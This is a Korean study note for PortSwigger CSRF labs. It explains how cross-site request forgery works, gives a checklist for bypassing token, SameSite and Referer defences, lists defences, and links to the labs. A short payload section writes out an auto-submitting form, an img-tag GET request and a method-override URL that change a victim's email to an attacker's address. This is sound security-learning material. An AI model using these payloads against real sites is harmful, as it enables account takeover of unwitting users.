# 크로스 사이트 요청 위조 (CSRF)

- 원문 주제: Cross-site request forgery (CSRF)
- 공식 랩 목록: [LABS.md](../../LABS.md#csrf)

> 강의 내용을 옮기지 말고, 이해한 내용을 내 말로 정리하세요.
>
> 아래 내용은 직접 정리한 초안입니다. 랩을 풀면서 고치고 덧붙이세요.

## 핵심 개념

로그인된 피해자가 공격자가 만든 페이지를 열면, 브라우저가 **쿠키를 자동으로 붙여** 원래 사이트로 요청을 보낸다. 상태를 바꾸는 요청(이메일 변경, 송금 등)이 이렇게 피해자 의지와 무관하게 실행되는 취약점.

성립 조건 세 가지:

1. 상태를 바꾸는 의미 있는 동작이 있다.
2. 세션을 쿠키로만 식별한다(요청에 예측 불가능한 값이 없다).
3. 요청 파라미터를 공격자가 모두 예측할 수 있다.

CSRF 토큰·SameSite 쿠키가 방어의 핵심이고, 이 랩들은 그 방어가 **허술하게 구현된** 경우를 파고든다.

## 공격 흐름 / 체크리스트

1. 상태 변경 요청을 찾고 파라미터를 확인한다.
2. CSRF 토큰이 있는지, 없으면 바로 공격 가능.
3. 토큰이 있으면 방어가 허술한지 본다.
   - 토큰 없이 보내면 통과되는가
   - GET으로 바꾸면 검증을 건너뛰는가
   - 토큰이 세션과 묶여 있지 않은가(남의 토큰 재사용)
   - 토큰이 쿠키에만 있고 그 쿠키를 주입할 수 있는가
4. SameSite 설정이면 메서드 오버라이드, 클라이언트 리다이렉트, 형제 도메인으로 우회를 시도한다.
5. 자동 제출 HTML 폼을 만들어 PoC를 완성한다.

## 자주 쓰는 페이로드

```text
# 자동 제출 폼 (상태 변경 요청 위조)
<form action="https://VICTIM/email/change" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
</form>
<script>document.forms[0].submit()</script>

# GET으로 바뀌는 경우
<img src="https://VICTIM/email/change?email=attacker@evil.com">

# SameSite Lax 우회: 메서드 오버라이드 (POST를 GET으로)
https://VICTIM/email/change?email=...&_method=POST
```

## 방어 방법

- 상태 변경 요청에 **세션에 묶인, 예측 불가능한 CSRF 토큰**을 요구한다.
- 토큰 검증을 메서드·존재 여부에 따라 건너뛰지 않는다.
- 쿠키에 `SameSite=Lax`(또는 Strict)를 설정한다.
- 민감한 동작은 재인증이나 추가 확인을 요구한다.

## 랩 풀이

풀이 노트는 이 폴더에 [템플릿](../_TEMPLATE.md)을 복사해서 만들고, 아래 '노트' 칸에 링크하세요.

| 상태 | 난이도 | 랩 | 노트 |
|:---:|---|---|---|
| ⬜ | 🟢 초급 | [방어가 전혀 없는 CSRF 취약점](https://portswigger.net/web-security/csrf/lab-no-defenses) |[풀이](01-no-defenses.md) |
| ⬜ | 🟡 중급 | [토큰 검증이 요청 메서드에 따라 달라지는 CSRF](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-request-method) |[풀이](02-token-validation-depends-on-request-method.md) |
| ⬜ | 🟡 중급 | [토큰 검증이 토큰 존재 여부에 따라 달라지는 CSRF](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-token-being-present) |[풀이](03-token-validation-depends-on-token-being-present.md) |
| ⬜ | 🟡 중급 | [토큰이 사용자 세션에 묶이지 않은 CSRF](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-not-tied-to-user-session) |[풀이](04-token-not-tied-to-user-session.md) |
| ⬜ | 🟡 중급 | [토큰이 세션이 아닌 쿠키에 묶인 CSRF](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-tied-to-non-session-cookie) |[풀이](05-token-tied-to-non-session-cookie.md) |
| ⬜ | 🟡 중급 | [토큰이 쿠키에 그대로 복제된 CSRF](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-duplicated-in-cookie) |[풀이](06-token-duplicated-in-cookie.md) |
| ⬜ | 🟡 중급 | [메서드 오버라이드로 SameSite Lax 우회하기](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-lax-bypass-via-method-override) |[풀이](07-samesite-lax-bypass-via-method-override.md) |
| ⬜ | 🟡 중급 | [클라이언트 측 리다이렉트로 SameSite Strict 우회하기](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-client-side-redirect) |[풀이](08-samesite-strict-bypass-via-client-side-redirect.md) |
| ⬜ | 🟡 중급 | [형제(sibling) 도메인으로 SameSite Strict 우회하기](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-sibling-domain) |[풀이](09-samesite-strict-bypass-via-sibling-domain.md) |
| ⬜ | 🟡 중급 | [Referer 검증이 헤더 존재 여부에 따라 달라지는 CSRF](https://portswigger.net/web-security/csrf/bypassing-referer-based-defenses/lab-referer-validation-depends-on-header-being-present) |[풀이](10-referer-validation-depends-on-header-being-present.md) |
| ⬜ | 🟡 중급 | [Referer 검증이 허술한 CSRF](https://portswigger.net/web-security/csrf/bypassing-referer-based-defenses/lab-referer-validation-broken) |[풀이](11-referer-validation-broken.md) |

## 참고

- [PortSwigger — CSRF](https://portswigger.net/web-security/csrf)
- [OWASP — CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
